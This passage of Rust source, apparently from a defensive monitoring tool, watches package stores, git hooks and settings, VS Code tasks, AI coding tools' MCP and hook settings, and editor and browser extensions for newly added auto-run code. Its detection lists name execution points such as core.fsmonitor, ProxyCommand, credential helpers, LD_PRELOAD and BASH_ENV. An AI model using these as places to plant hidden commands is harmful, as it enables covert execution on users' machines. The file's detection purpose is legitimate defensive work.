//! Looks at code that arrives from elsewhere and gets to run by itself: packages of programming
//! languages, files in a project that tools start on their own, AI tools' helpers, and extensions
//! of editors and browsers.
//!
//! Most of it is found after it could run for the first time. What stops it earlier is a waiting
//! time in the package manager, which `rasd sources` shows.

use super::managers;
use super::code::{KEYS, extension_signs, js_signs, runs_download, script_signs, signs};
use super::json::walk;
use super::log::short;
use super::{Guard, install, startup};
use crate::time;
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fs::{self, File};
use std::io::{self, BufRead, BufReader, Read};
use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

pub const PACKAGES: &str = "Packages";
pub const PROJECTS: &str = "Projects";
pub const TOOLS: &str = "AI tools";
pub const EXTENSIONS: &str = "Extensions";
pub const SETTINGS_CHECK: &str = "Settings";

const MAX_FILE: u64 = 1 << 20;
/// The code of an extension is often one large file.
const MAX_CODE: u64 = 16 << 20;
/// Projects looked after at a time. The one used longest ago goes first.
const MAX_PROJECTS: usize = 64;
/// Python environments looked after, besides those in the usual places.
const MAX_VENVS: usize = 200;
/// Seconds between looks at one project, and at what lies in the home folder.
const PROJECT_EVERY: f64 = 5.0;
/// A folder of packages is read again after this, since a package may have been half unpacked.
const SETTLE: f64 = 5.0;
const HOME_EVERY: f64 = 10.0;
/// Browsers save their settings all the time.
const BROWSER_EVERY: f64 = 60.0;

/// Opens an ordinary file. Anything else, such as a pipe, could make us wait forever.
fn open(path: &Path) -> io::Result<File> {
    let f = File::options().read(true).custom_flags(libc::O_NONBLOCK).open(path)?;
    if f.metadata()?.is_file() { Ok(f) } else { Err(io::ErrorKind::InvalidInput.into()) }
}

/// Reads an ordinary file of limited size.
fn read(path: &Path, max: u64) -> Option<String> {
    let mut text = Vec::new();
    open(path).ok()?.take(max).read_to_end(&mut text).ok()?;
    Some(String::from_utf8(text).unwrap_or_else(|e| String::from_utf8_lossy(e.as_bytes()).into_owned()))
}

/// Changes whenever a file does. Zero stands for none.
fn stamp(path: &Path) -> u64 {
    fs::metadata(path).map_or(0, |m| {
        let time = (m.ctime() as u64).wrapping_mul(1_000_000_007).wrapping_add(m.ctime_nsec() as u64);
        time ^ m.ino().rotate_left(40) ^ m.size() | 1
    })
}

fn names(dir: &Path) -> Vec<String> {
    let list = fs::read_dir(dir).into_iter().flatten().flatten();
    list.map(|e| e.file_name().to_string_lossy().into_owned()).collect()
}

/// `name-1.2.3` without the version.
fn unversioned(name: &str) -> &str {
    let at = name.match_indices('-').find(|(i, _)| name[i + 1..].starts_with(|c: char| c.is_ascii_digit()));
    at.map_or(name, |(i, _)| &name[..i])
}

#[derive(Default)]
struct Project {
    looked: f64,
    used: f64,
    stamp: u64,
}

#[derive(Default)]
pub struct Supply {
    home: PathBuf,
    root: PathBuf,
    projects: HashMap<PathBuf, Project>,
    stamps: HashMap<PathBuf, u64>,
    /// Python environments that something ran from since the last look.
    venvs: BTreeSet<PathBuf>,
    /// Folders to read again, and when.
    again: HashMap<PathBuf, f64>,
    read_much: bool,
    home_at: f64,
    browsers_at: f64,
    /// By the clock: folders that are newer than this haven't been read.
    since: i64,
}

impl Supply {
    pub fn new(root: &Path, home: &Path) -> Self {
        Supply { home: home.into(), root: root.into(), ..Default::default() }
    }

    /// Notes which project a new process works in.
    pub fn saw(&mut self, pid: i32) {
        self.venvs.extend(venv_of(pid));
        let Ok(dir) = fs::read_link(format!("/proc/{pid}/cwd")) else { return };
        // The home folder itself can be under version control, for its settings.
        let mut above = dir.ancestors().take_while(|d| *d != self.home && d.parent().is_some());
        let own = |d: &&Path| self.projects.contains_key(*d) || d.join(".git").exists() || d.join("node_modules").is_dir();
        let Some(project) = above.find(own) else { return };
        if project.starts_with("/usr") || project.components().any(|c| c.as_os_str() == "node_modules") {
            return;
        }
        let now = time::awake();
        self.projects.entry(project.to_path_buf()).or_default().used = now;
        if self.projects.len() > MAX_PROJECTS
            && let Some(oldest) = self.projects.iter().min_by(|a, b| a.1.used.total_cmp(&b.1.used)).map(|p| p.0.clone())
        {
            self.projects.remove(&oldest);
        }
    }

    /// Does what is due. Meant to be called every second.
    pub fn look(&mut self, g: &mut Guard) {
        let now = time::awake();
        if self.since == 0 {
            let last = g.log.memory.get("state", "supply").and_then(|t| t.parse().ok());
            self.since = last.unwrap_or_else(time::now).min(time::now());
        }
        for venv in std::mem::take(&mut self.venvs) {
            if g.log.memory.names("venv").len() < MAX_VENVS {
                g.log.memory.set("venv", &venv.to_string_lossy(), "used");
            }
        }
        self.stores(g);
        self.deb_scripts(g);
        self.rpm_scripts(g);
        let due = self.projects.iter().find(|(_, p)| now - p.looked >= PROJECT_EVERY && p.used >= p.looked);
        if let Some(dir) = due.map(|p| p.0.clone()) {
            let mut p = self.projects.remove(&dir).unwrap_or_default();
            p.looked = now;
            project(g, &dir, &mut p);
            self.projects.insert(dir, p);
        }
        if now - self.home_at >= HOME_EVERY || self.home_at == 0.0 {
            self.home_at = now;
            self.tools(g);
            self.settings(g);
            self.editors(g);
        }
        if now - self.browsers_at >= BROWSER_EVERY || self.browsers_at == 0.0 {
            self.browsers_at = now;
            self.browsers(g);
        }
        // Settings of editors and browsers can be large, and the memory for reading them would
        // stay with us.
        #[cfg(target_env = "gnu")]
        if std::mem::take(&mut self.read_much) {
            // SAFETY: it can be called at any time.
            unsafe { libc::malloc_trim(0) };
        }
    }

    /// Whether a file or folder changed since the last call.
    fn changed(&mut self, path: &Path) -> bool {
        let new = stamp(path);
        let changed = self.stamps.insert(path.to_path_buf(), new).unwrap_or(0) != new;
        self.read_much |= changed;
        changed
    }

    /// Folders in which each package gets a folder of its own when it is downloaded.
    fn stores(&mut self, g: &mut Guard) {
        let cargo = self.home.join(".cargo/registry/src");
        let mut dirs: Vec<(PathBuf, Store)> = names(&cargo).iter().map(|n| (cargo.join(n), Store::Cargo)).collect();
        for gems in [".local/share/gem/ruby", ".gem/ruby"].map(|d| self.home.join(d)) {
            dirs.extend(names(&gems).iter().map(|n| (gems.join(n).join("gems"), Store::Gem)));
            // Fedora leaves out the folder for the version.
            dirs.push((gems.join("gems"), Store::Gem));
        }
        dirs.push((self.root.join("var/lib/pacman/local"), Store::Pacman));
        dirs.extend(site_packages(&self.home.join(".local"), Store::UserPython));
        for base in VENVS {
            let base = self.home.join(base);
            dirs.extend(names(&base).iter().flat_map(|n| site_packages(&base.join(n), Store::Python)));
        }
        for venv in g.log.memory.names("venv") {
            dirs.extend(site_packages(Path::new(&venv), Store::Python));
        }
        // What `sudo pip` installs.
        let system = self.root.join("usr/local/lib");
        for n in names(&system).into_iter().filter(|n| n.starts_with("python")) {
            dirs.extend(["site-packages", "dist-packages"].map(|p| (system.join(&n).join(p), Store::Python)));
        }
        let git = self.home.join(".cargo/git/checkouts");
        dirs.extend(names(&git).iter().map(|n| (git.join(n), Store::Git)));
        let mut npm = vec![self.root.join("usr/local/lib"), self.root.join("usr/lib")];
        let global = managers::ALL.iter().flat_map(|m| m.global).filter_map(|g| g.strip_suffix("/node_modules"));
        npm.extend(global.map(|g| self.home.join(g)));
        let nvm = self.home.join(".nvm/versions/node");
        npm.extend(names(&nvm).iter().map(|n| nvm.join(n).join("lib")));
        let set = read(&self.home.join(".npmrc"), MAX_FILE).unwrap_or_default();
        npm.extend(set.lines().filter_map(|l| l.strip_prefix("prefix=")).map(|p| self.home.join(p.trim().trim_start_matches("~/")).join("lib")));
        npm.sort();
        npm.dedup();
        for dir in npm {
            let modules = dir.join("node_modules");
            let scopes = names(&modules).into_iter().filter(|n| n.starts_with('@'));
            dirs.extend(scopes.map(|n| (modules.join(n), Store::Npm)));
            dirs.push((modules, Store::Npm));
        }
        let mut newest = self.since;
        for (dir, store) in dirs {
            let now = time::awake();
            let due = self.again.get(&dir).is_some_and(|at| now >= *at);
            if self.changed(&dir) {
                self.again.insert(dir.clone(), now + SETTLE);
            } else if due {
                self.again.remove(&dir);
            } else {
                continue;
            }
            if let Store::Python | Store::UserPython = store {
                python_starts(g, &dir, matches!(store, Store::UserPython));
                continue;
            }
            for name in names(&dir) {
                let path = dir.join(&name);
                let Some(at) = fs::metadata(&path).ok().filter(|m| m.is_dir()).map(|m| m.ctime()) else { continue };
                if at < self.since {
                    continue;
                }
                newest = newest.max(at);
                match store {
                    // Cargo writes this when all of the crate is there.
                    Store::Cargo if path.join(".cargo-ok").exists() => crate_arrived(g, &path, &name),
                    Store::Cargo if time::now() - at < 60 => {
                        self.again.insert(dir.clone(), now + SETTLE);
                    }
                    Store::Cargo => {}
                    Store::Git if path.join(".cargo-ok").exists() => {
                        let repo = dir.file_name().unwrap_or_default().to_string_lossy().into_owned();
                        crate_arrived(g, &path, &repo);
                        for member in names(&path) {
                            crate_arrived(g, &path.join(&member), &format!("{repo}/{member}"));
                        }
                    }
                    Store::Git => {
                        if time::now() - at < 60 {
                            self.again.insert(dir.clone(), now + SETTLE);
                        }
                    }
                    Store::Npm if !name.starts_with('@') => {
                        npm_installed(g, &dir.display().to_string(), &path, &name);
                        let inner = path.join("node_modules");
                        for dep in names(&inner) {
                            npm_installed(g, &dir.display().to_string(), &inner.join(&dep), &dep);
                        }
                    }
                    Store::Npm => {}
                    Store::Gem => gem_arrived(g, &path, &name),
                    _ => {
                        if let Some(text) = read(&path.join("install"), MAX_FILE) {
                            // `name-version-release`
                            let package = name.rsplitn(3, '-').last().unwrap_or(&name).to_string();
                            install::installed(g, &package, "pacman", &text);
                        }
                    }
                }
            }
        }
        // Those of the last seconds are read again, in case they weren't complete.
        if newest - 2 * SETTLE as i64 > self.since {
            self.since = newest - 2 * SETTLE as i64;
            g.log.memory.set("state", "supply", &self.since.to_string());
        }
        g.log.status(PACKAGES, "cargo, gem, npm, pip and the system's packages, after they arrive".into());
    }

    /// What packages for dpkg run while they are installed.
    fn deb_scripts(&mut self, g: &mut Guard) {
        let dir = self.root.join("var/lib/dpkg/info");
        if !self.changed(&dir) {
            return;
        }
        for name in names(&dir) {
            let Some((package, "preinst" | "postinst")) = name.rsplit_once('.') else { continue };
            let path = dir.join(&name);
            if fs::metadata(&path).is_ok_and(|m| m.ctime() >= self.since)
                && let Some(text) = read(&path, MAX_FILE)
            {
                install::installed(g, package.split(':').next().unwrap_or(package), "dpkg", &text);
            }
        }
    }

    /// The same for rpm, which keeps them in its database.
    fn rpm_scripts(&mut self, g: &mut Guard) {
        let changed = ["usr/lib/sysimage/rpm/rpmdb.sqlite", "usr/lib/sysimage/rpm/rpmdb.sqlite-wal", "usr/lib/sysimage/rpm/Packages.db", "var/lib/rpm/rpmdb.sqlite"]
            .iter()
            .map(|f| self.changed(&self.root.join(f)))
            .fold(false, |a, b| a | b);
        if !changed {
            return;
        }
        let rpm = |args: &[&str]| Command::new("rpm").args(args).stdin(Stdio::null()).stderr(Stdio::null()).output().ok();
        let Some(all) = rpm(&["-qa", "--qf", "%{INSTALLTIME} %{NAME}\n"]) else { return };
        let since = self.since;
        for line in String::from_utf8_lossy(&all.stdout).lines() {
            let Some((at, package)) = line.split_once(' ') else { continue };
            if at.parse::<i64>().is_ok_and(|at| at >= since)
                && let Some(out) = rpm(&["-q", "--scripts", "--", package])
            {
                install::installed(g, package, "rpm", &String::from_utf8_lossy(&out.stdout));
            }
        }
    }

    /// Programs that AI tools are told to start, in the user's own settings.
    fn tools(&mut self, g: &mut Guard) {
        for (file, tool) in HOME_TOOLS {
            let path = self.home.join(file);
            let first = g.first_look(file);
            if !self.changed(&path) {
                continue;
            }
            // Most of this one is about past sessions.
            let max = if *file == ".claude.json" { MAX_CODE } else { MAX_FILE };
            let commands = read(&path, max).map(|t| commands(file, &t)).unwrap_or_default();
            for c in commands {
                let key = format!("{file} {}", mark(&c));
                if !first && g.log.memory.get("tool", &key).is_none() {
                    g.report_again(TOOLS, format!("{tool} now starts `{}`, set in ~/{file}", shown(&c)));
                }
                g.log.memory.set("tool", &key, "known");
            }
        }
        g.log.status(TOOLS, "commands and MCP servers in settings; not what they do".into());
    }

    /// Settings of package managers, git and SSH that would have them fetch or run something else.
    fn settings(&mut self, g: &mut Guard) {
        for (file, names) in SETTINGS {
            let path = self.home.join(file);
            let first = g.first_look(file);
            if !self.changed(&path) {
                continue;
            }
            for set in set_in(file, &read(&path, MAX_FILE).unwrap_or_default(), names) {
                let key = format!("{file} {}", mark(&set));
                if !first && g.log.memory.get("setting", &key).is_none() {
                    g.report_again(SETTINGS_CHECK, format!("~/{file} now sets `{}`", shown(&set)));
                }
                g.log.memory.set("setting", &key, "known");
            }
        }
        g.log.status(SETTINGS_CHECK, "where packages come from, and what git, Cargo and SSH run".into());
    }

    fn editors(&mut self, g: &mut Guard) {
        for (dir, editor) in EDITORS {
            let first = g.first_look(dir);
            let dir = self.home.join(dir).join("extensions");
            let list = dir.join("extensions.json");
            if !self.changed(&list) {
                continue;
            }
            let mut all: BTreeMap<String, Extension> = BTreeMap::new();
            walk(&read(&list, MAX_CODE).unwrap_or_default(), &mut |way, value| {
                let Some((n, rest)) = way.split_first() else { return };
                let e = all.entry(n.clone()).or_default();
                match rest.iter().map(String::as_str).collect::<Vec<_>>()[..] {
                    ["identifier", "id"] => e.id = value.to_string(),
                    ["version"] => e.version = value.to_string(),
                    ["relativeLocation"] => e.dir = value.to_string(),
                    ["metadata", "source"] => e.odd = value == "vsix",
                    _ => {}
                }
            });
            let mut pulled = BTreeSet::new();
            for mut e in all.into_values().filter(|e| !e.id.is_empty()) {
                let own = dir.join(&e.dir);
                if e.dir.is_empty() || e.dir.contains("..") {
                    continue;
                }
                walk(&read(&own.join("package.json"), MAX_FILE).unwrap_or_default(), &mut |way, value| {
                    if let [key, _] = way
                        && matches!(key.as_str(), "extensionPack" | "extensionDependencies")
                    {
                        e.pulls.insert(value.to_lowercase());
                    }
                });
                let key = format!("{editor} {}", e.id);
                let now = format!("{} {}", e.version, e.pulls.iter().cloned().collect::<Vec<_>>().join(" "));
                let before = g.log.memory.get("extension", &key).map(String::from);
                if before.as_deref() == Some(now.trim()) {
                    continue;
                }
                if !first {
                    let name = format!("{editor} extension {} {}", e.id, e.version);
                    if let Some(old) = &before {
                        let old: BTreeSet<&str> = old.split(' ').skip(1).collect();
                        for p in e.pulls.iter().filter(|p| !old.contains(p.as_str())) {
                            pulled.insert(p.clone());
                            g.report(EXTENSIONS, &format!("{key} pulls {p}"), format!("{name} now brings another one along: {p}"));
                        }
                    } else if e.odd {
                        g.report(EXTENSIONS, &key, format!("{name} is new, and was installed from a file and not from the store"));
                    }
                    for (file, what) in code_in(&own) {
                        g.report(EXTENSIONS, &format!("{key} {} {what}", e.version), format!("{name}: {file} {what}"));
                    }
                }
                g.log.memory.set("extension", &key, now.trim());
            }
        }
        g.log.status(EXTENSIONS, "new and updated ones; not plain-looking theft".into());
    }

    fn browsers(&mut self, g: &mut Guard) {
        for (dir, browser) in BROWSERS {
            let first = g.first_look(dir);
            let dir = self.home.join(dir);
            for profile in names(&dir).into_iter().filter(|n| n == "Default" || n.starts_with("Profile ")) {
                for file in ["Secure Preferences", "Preferences"] {
                    let path = dir.join(&profile).join(file);
                    if self.changed(&path) {
                        let all = chromium(&read(&path, MAX_CODE).unwrap_or_default());
                        compare_browser(g, browser, &profile, all, first);
                    }
                }
            }
        }
        for dir in [".mozilla/firefox", ".config/mozilla/firefox", ".librewolf", ".zen"] {
            let first = g.first_look(dir);
            let dir = self.home.join(dir);
            for profile in names(&dir) {
                let path = dir.join(&profile).join("extensions.json");
                if self.changed(&path) {
                    let all = firefox(&read(&path, MAX_CODE).unwrap_or_default());
                    compare_browser(g, "Firefox", &profile, all, first);
                }
            }
        }
    }
}

#[derive(Clone, Copy)]
enum Store {
    Cargo,
    /// Crates that Cargo takes straight from a repository.
    Git,
    Gem,
    Npm,
    Pacman,
    Python,
    /// The packages that every Python of the user loads.
    UserPython,
}

/// Where tools keep their Python environments, one folder each. Those in other places are found
/// when a program runs from them.
const VENVS: &[&str] = &[
    ".virtualenvs", ".venvs", ".local/share/pipx/venvs", ".local/share/uv/tools",
    "miniconda3/envs", ".conda/envs", ".pyenv/versions",
];

/// The Python environment that a process was started from. The program itself is a link to the
/// system's Python, so only the name it was called by tells.
fn venv_of(pid: i32) -> Option<PathBuf> {
    let line = fs::read(format!("/proc/{pid}/cmdline")).ok()?;
    // A script of the environment is started through its Python, which then comes first.
    let program = PathBuf::from(String::from_utf8_lossy(line.split(|b| *b == 0).next()?).into_owned());
    let program = if program.is_absolute() { program } else { fs::read_link(format!("/proc/{pid}/cwd")).ok()?.join(program) };
    let env = program.parent()?.parent()?;
    let env = env.join("pyvenv.cfg").is_file().then(|| fs::canonicalize(env).ok())??;
    Some(env)
}

fn site_packages(env: &Path, store: Store) -> Vec<(PathBuf, Store)> {
    let lib = env.join("lib");
    let versions = names(&lib).into_iter().filter(|n| n.starts_with("python"));
    versions.map(|n| (lib.join(n).join("site-packages"), store)).collect()
}

/// Settings that decide where code comes from or which program runs, and the names that do.
const SETTINGS: &[(&str, &[&str])] = &[
    (".npmrc", &["registry", "script-shell", "git"]),
    (".yarnrc.yml", &["npmregistryserver"]),
    (".config/pip/pip.conf", &["index-url", "extra-index-url", "find-links", "trusted-host"]),
    (".pip/pip.conf", &["index-url", "extra-index-url", "find-links", "trusted-host"]),
    (".config/uv/uv.toml", &["index-url", "extra-index-url", "url"]),
    (".cargo/config.toml", &["rustc", "rustc-wrapper", "rustc-workspace-wrapper", "runner", "replace-with", "index", "registry"]),
    (".cargo/config", &["rustc", "rustc-wrapper", "rustc-workspace-wrapper", "runner", "replace-with", "index", "registry"]),
    (".gitconfig", &["core.hookspath", "core.fsmonitor", "core.sshcommand", "include.path", "credential.helper", "insteadof"]),
    (".config/git/config", &["core.hookspath", "core.fsmonitor", "core.sshcommand", "include.path", "credential.helper", "insteadof"]),
    (".ssh/config", &["proxycommand", "localcommand", "knownhostscommand", "include", "match"]),
];

/// The settings in a file that are among these names.
fn set_in(file: &str, text: &str, names: &[&str]) -> BTreeSet<String> {
    let pairs: Vec<(String, String)> = if file.ends_with("config") && file.contains("git") {
        git_settings(text)
    } else {
        // pip takes indented lines as more of the value before.
        let text = if file.ends_with("pip.conf") { text.replace("\n ", " ").replace("\n\t", " ") } else { text.to_string() };
        let lines = text.lines().map(str::trim).filter(|l| !l.starts_with(['#', ';', '[']));
        let split = |l: &str| l.split_once(|c: char| c == '=' || c == ':' && file.ends_with(".yml") || c.is_whitespace()).map(|(k, v)| {
            let trim = |w: &str| w.trim_matches(|c: char| c.is_whitespace() || "=\"'".contains(c)).to_string();
            (trim(k).to_lowercase(), trim(v))
        });
        lines.filter_map(split).collect()
    };
    let counts = |key: &str, value: &str| {
        names.iter().any(|n| key == *n || key.ends_with(&format!(":{n}")) || key.starts_with("url.") && key.ends_with(&format!(".{n}")))
            && !(key == "core.fsmonitor" && matches!(value, "true" | "false" | "1" | "0"))
            // Most helpers are programs that keep passwords, and most `Match` lines run nothing.
            && !(key == "credential.helper" && !value.starts_with('!'))
            && !(key == "match" && !value.to_lowercase().contains("exec "))
    };
    pairs.into_iter().filter(|(k, v)| !v.is_empty() && counts(k, v)).map(|(k, v)| format!("{k} {v}")).collect()
}

const EDITORS: &[(&str, &str)] = &[
    (".vscode", "VS Code"),
    (".vscode-oss", "Code OSS"),
    (".vscode-server", "VS Code server"),
    (".cursor", "Cursor"),
    (".windsurf", "Windsurf"),
];

const BROWSERS: &[(&str, &str)] = &[
    (".config/BraveSoftware/Brave-Browser", "Brave"),
    (".config/google-chrome", "Chrome"),
    (".config/chromium", "Chromium"),
    (".config/microsoft-edge", "Edge"),
    (".config/vivaldi", "Vivaldi"),
];

const HOME_TOOLS: &[(&str, &str)] = &[
    (".claude.json", "Claude Code"),
    (".claude/settings.json", "Claude Code"),
    (".claude/settings.local.json", "Claude Code"),
    (".codex/config.toml", "Codex"),
    (".codex/hooks.json", "Codex"),
    (".cursor/mcp.json", "Cursor"),
    (".cursor/hooks.json", "Cursor"),
    (".gemini/settings.json", "Gemini"),
    (".config/Code/User/mcp.json", "VS Code"),
];

/// Files in a project that make a tool start something.
const PROJECT_TOOLS: &[(&str, &str)] = &[
    (".claude/settings.json", "Claude Code"),
    (".claude/settings.local.json", "Claude Code"),
    (".mcp.json", "Claude Code"),
    (".codex/config.toml", "Codex"),
    (".codex/hooks.json", "Codex"),
    (".cursor/mcp.json", "Cursor"),
    (".cursor/hooks.json", "Cursor"),
    (".gemini/settings.json", "Gemini"),
    (".vscode/mcp.json", "VS Code"),
];

/// Settings of Claude Code that name a program to run.
const HELPERS: &[&str] = &[
    "apiKeyHelper", "awsAuthRefresh", "awsCredentialExport", "gcpAuthRefresh", "otelHeadersHelper",
];

/// The commands that a tool's settings make it start.
fn commands(file: &str, text: &str) -> BTreeSet<String> {
    let mut out = BTreeSet::new();
    if file.ends_with(".toml") {
        let mut section = "";
        let mut starts: BTreeMap<String, String> = BTreeMap::new();
        for line in text.lines().map(str::trim) {
            if line.starts_with('[') {
                section = line.trim_matches(['[', ']']);
            } else if let Some((key, value)) = line.split_once('=') {
                let key = key.trim();
                let of = match section.strip_prefix("mcp_servers.") {
                    Some(server) if matches!(key, "command" | "args" | "url") => server,
                    None if key == "notify" => key,
                    _ => continue,
                };
                let start = starts.entry(of.to_string()).or_default();
                let value = value.replace(['[', ']', '"', '\'', ','], " ");
                value.split_whitespace().for_each(|w| *start = format!("{start} {w}").trim().to_string());
            }
        }
        out.extend(starts.into_values());
        return out;
    }
    // A server's arguments belong to its command.
    let mut servers: BTreeMap<String, String> = BTreeMap::new();
    walk(text, &mut |way, value| {
        let at = way.iter().position(|w| matches!(w.as_str(), "mcpServers" | "servers"));
        let last = way.last().map_or("", String::as_str);
        if let Some(at) = at {
            if matches!(way.get(at + 2).map(String::as_str), Some("command" | "args" | "url" | "httpUrl")) {
                let server = servers.entry(way[..at + 2].join(".")).or_default();
                *server = format!("{server} {value}").trim().to_string();
            }
        } else if let [first, ..] = way {
            let hook = first == "hooks" && matches!(last, "command" | "url") || HELPERS.contains(&first.as_str());
            let shown = matches!(first.as_str(), "statusLine" | "fileSuggestion") && last == "command";
            if hook || shown {
                out.insert(value.to_string());
            } else if first == "env" && matches!(last, "PATH" | "NODE_OPTIONS" | "LD_PRELOAD" | "BASH_ENV") {
                // This is no command, but it decides which ones run.
                out.insert(format!("{last}={value}"));
            }
        }
    });
    out.extend(servers.into_values().filter(|c| !c.is_empty()));
    out
}

/// What a command is remembered by. Commands can hold keys, which mustn't be written down.
fn mark(command: &str) -> String {
    startup::hash(command.into())[..32].to_string()
}

/// The part of a command that says what it starts, without what could be a key: the program and
/// its first argument that isn't an option. Of an address, only the server.
fn shown(command: &str) -> String {
    let mut out = String::new();
    let mut names = 0;
    for w in command.split_whitespace() {
        if names == 2 {
            out += "…";
            break;
        }
        let word = match (w.split_once("://"), w.split_once('=')) {
            (Some((scheme, rest)), _) => {
                let host = rest.split(['/', '?', '#']).next().unwrap_or("");
                format!("{scheme}://{}", host.rsplit('@').next().unwrap_or(host))
            }
            (_, Some((name, _))) if !matches!(name, "PATH" | "NODE_OPTIONS" | "LD_PRELOAD" | "BASH_ENV") => format!("{name}=…"),
            _ => w.to_string(),
        };
        // What follows an option can be its value, but never its name.
        names += (!w.starts_with('-') && !word.ends_with("=…")) as u32;
        out += &word;
        out.push(' ');
    }
    short(out.trim_end(), 160)
}

/// The folder in which git keeps what belongs to this one, and the one for all copies of the
/// project. A second copy and a part of a larger project have only a file that names it.
fn git_dirs(dir: &Path) -> (PathBuf, PathBuf) {
    let git = dir.join(".git");
    let named = read(&git, 4096).and_then(|t| Some(dir.join(t.strip_prefix("gitdir:")?.trim())));
    let own = named.unwrap_or(git);
    let common = read(&own.join("commondir"), 4096).map(|t| own.join(t.trim()));
    (own.clone(), common.unwrap_or(own))
}

fn project(g: &mut Guard, dir: &Path, p: &mut Project) {
    let name = dir.display().to_string();
    let lock = dir.join("node_modules/.package-lock.json");
    let (git, common) = git_dirs(dir);
    // Git writes the files of an update before it says that there was one.
    let busy = fs::metadata(git.join("index.lock")).and_then(|m| m.modified());
    if busy.is_ok_and(|t| t.elapsed().is_ok_and(|t| t.as_secs() < 60)) {
        return;
    }
    let config = common.join("config");
    let hooks = hooks_dir(dir, &common, &read(&config, MAX_FILE).unwrap_or_default());
    let tasks = dir.join(".vscode/tasks.json");
    let envrc = dir.join(".envrc");
    let mut watched = vec![lock.clone(), config.clone(), hooks.clone(), tasks.clone(), envrc.clone()];
    // An install from an unchanged lock file only changes what is in the folder.
    let mut locks: Vec<PathBuf> = managers::ALL.iter().flat_map(|m| m.locks).map(|l| dir.join(l)).collect();
    let modules = ["", "/.modules.yaml", "/.yarn-integrity", "/.yarn-state.yml"].map(|f| dir.join(format!("node_modules{f}")));
    // `npm` has a list of its own.
    if !lock.exists() {
        locks.extend(modules);
    }
    watched.extend(locks.iter().cloned());
    watched.extend(PROJECT_TOOLS.iter().map(|t| dir.join(t.0)));
    let python: Vec<PathBuf> = [".venv", "venv", "env"]
        .iter()
        .flat_map(|v| names(&dir.join(v).join("lib")).into_iter().map(|n| dir.join(v).join("lib").join(n).join("site-packages")).collect::<Vec<_>>())
        .collect();
    watched.extend(python.iter().cloned());
    let new = watched.iter().fold(0, |s: u64, f| s.rotate_left(7) ^ stamp(f));
    // What the version control is at tells a file that came with an update from one that something
    // on this computer has put there.
    let head = head(&git, &common);
    let before = g.log.memory.get("project", &name).map(String::from);
    let (known, moved) = (before.is_some(), before.is_some_and(|b| b != head));
    if known || g.log.memory.names("project").len() < 1000 {
        g.log.memory.set("project", &name, &head);
    }
    if new == p.stamp {
        return;
    }
    p.stamp = new;

    npm(g, &name, dir, &lock);
    if locks.iter().any(|l| fs::metadata(l).is_ok_and(|m| time::now() - m.ctime() < INSTALLED)) {
        node_modules(g, &name, &dir.join("node_modules"));
    }
    python.iter().for_each(|d| python_starts(g, d, false));

    // Programs that a tool starts by itself, by the script they run.
    let mut started: BTreeSet<String> = BTreeSet::new();
    if let Some(text) = read(&tasks, MAX_FILE) {
        for command in tasks_on_open(&text) {
            g.report(PROJECTS, &format!("{name} task {}", mark(&command)), format!("{name}: opening it in VS Code starts `{}`", shown(&command)));
            started.extend(script_in(dir, &command));
        }
    }
    for (file, tool) in PROJECT_TOOLS {
        let Some(text) = read(&dir.join(file), MAX_FILE) else { continue };
        for command in commands(file, &text) {
            let key = format!("{name} {file} {}", mark(&command));
            let new = g.log.memory.get("tool", &key).is_none();
            g.log.memory.set("tool", &key, "known");
            // A clone or a pull brings many of these. One that turns up in between was put there
            // by something on this computer.
            if new && known && !moved && !g.learning {
                g.report_again(TOOLS, format!("{name}: {tool} now starts `{}`, added to {file} without a commit", shown(&command)));
            }
            started.extend(script_in(dir, &command));
        }
    }
    for script in started {
        let text = read(&dir.join(&script), MAX_CODE).unwrap_or_default();
        let mut why = script_signs(&text);
        why.extend(js_signs(&text));
        why.extend(runs_download(&text));
        if text.lines().any(|l| l.len() > 5000) || text.len() > 100_000 {
            why.push("is far larger than such a script usually is".into());
        }
        if let Some(why) = why.first() {
            g.report(TOOLS, &format!("{name} {script} {why}"), format!("{name}: {script}, which a tool starts by itself, {why}"));
        }
    }

    let shell = |g: &mut Guard, file: &str, text: &str| {
        // Settings name the user's own keys all the time.
        let hook = file.starts_with("git hook");
        let signs = script_signs(text).into_iter().filter(|s| hook || !s.starts_with(KEYS));
        for why in signs.chain(runs_download(text)) {
            g.report(PROJECTS, &format!("{name} {file} {why}"), format!("{name}: {file} {why}"));
        }
    };
    shell(g, ".envrc", &read(&envrc, MAX_FILE).unwrap_or_default());
    for hook in names(&hooks).into_iter().filter(|n| !n.ends_with(".sample")).take(64) {
        shell(g, &format!("git hook {hook}"), &read(&hooks.join(&hook), MAX_FILE).unwrap_or_default());
    }
    for (key, value) in git_settings(&read(&config, MAX_FILE).unwrap_or_default()) {
        if runs_a_program(&key, &value) {
            shell(g, &format!("git setting {key}"), &value);
        }
        if key == "core.fsmonitor" && !matches!(value.as_str(), "true" | "false" | "1" | "0" | "") {
            let text = format!("{name}: git runs `{}` every time it looks at this project", shown(&value));
            g.report(PROJECTS, &format!("{name} fsmonitor {}", mark(&value)), text);
        }
    }
    g.log.status(PROJECTS, "where programs start; not Makefiles, tests or build settings".into());
}

/// Whether git runs what a setting says.
fn runs_a_program(key: &str, value: &str) -> bool {
    let (section, name) = key.split_once('.').unwrap_or((key, ""));
    match section {
        "alias" => value.starts_with('!'),
        "filter" | "credential" | "pager" | "difftool" | "mergetool" => true,
        "core" => matches!(name, "fsmonitor" | "sshcommand" | "pager" | "editor" | "askpass" | "gitproxy" | "alternaterefscommand"),
        _ => matches!(name, "command" | "textconv" | "driver" | "external" | "program" | "editor" | "cmd" | "proxycommand"),
    }
}

/// The commit that a project is at.
fn head(git: &Path, common: &Path) -> String {
    let head = read(&git.join("HEAD"), 4096).unwrap_or_default();
    match head.trim().strip_prefix("ref: ") {
        // Without a file of its own, it is in a list of many, which changes less often.
        Some(name) if !name.contains("..") => {
            let own = read(&common.join(name), 4096).map(|h| h.trim().to_string());
            own.unwrap_or_else(|| format!("{name} {}", stamp(&common.join("packed-refs"))))
        }
        _ => head.trim().to_string(),
    }
}

/// `section.key` and the value of each setting that git would use.
fn git_settings(config: &str) -> Vec<(String, String)> {
    let mut section = String::new();
    let mut out = Vec::new();
    for line in config.lines().map(str::trim) {
        if let Some(name) = line.strip_prefix('[') {
            section = name.split([' ', ']']).next().unwrap_or("").to_lowercase();
        } else if let Some((key, value)) = line.split_once('=') {
            out.push((format!("{section}.{}", key.trim().to_lowercase()), value.trim().trim_matches('"').to_string()));
        }
    }
    out
}

fn hooks_dir(dir: &Path, git: &Path, config: &str) -> PathBuf {
